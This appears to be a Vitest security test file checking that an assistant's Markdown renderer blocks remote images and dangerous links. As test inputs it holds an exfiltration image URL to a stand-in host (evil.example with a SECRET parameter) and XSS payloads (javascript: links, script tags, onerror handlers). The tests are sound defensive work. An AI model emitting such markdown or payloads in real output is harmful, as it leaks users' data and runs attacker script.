import { describe, expect, it } from 'vitest';
import { renderToStaticMarkup } from 'react-dom/server';
import { createElement } from 'react';
import Markdown from '../../features/workspace/Markdown.jsx';

const html = (md) => renderToStaticMarkup(createElement(Markdown, null, md));

describe('assistant markdown is safe (SEC F-03)', () => {
  it('never renders remote images (zero-click exfiltration)', () => {
    const out = html('Done ![x](https://evil.example/p?d=SECRET)');
    expect(out).not.toMatch(/<img/i);
    expect(out).toMatch(/not loaded/);
  });
  it('drops dangerous link schemes and raw HTML', () => {
    const out = html('[a](javascript:alert(1)) [b](data:text/html,x) <script>alert(1)</script> <img src=x onerror=alert(1)>');
    expect(out).not.toMatch(/javascript:|data:text|<script|onerror/i);
  });
  it('keeps normal links, opening safely', () => {
    const out = html('[site](https://example.com)');
    expect(out).toMatch(/href="https:\/\/example.com"/);
    expect(out).toMatch(/rel="noreferrer noopener nofollow"/);
  });
});
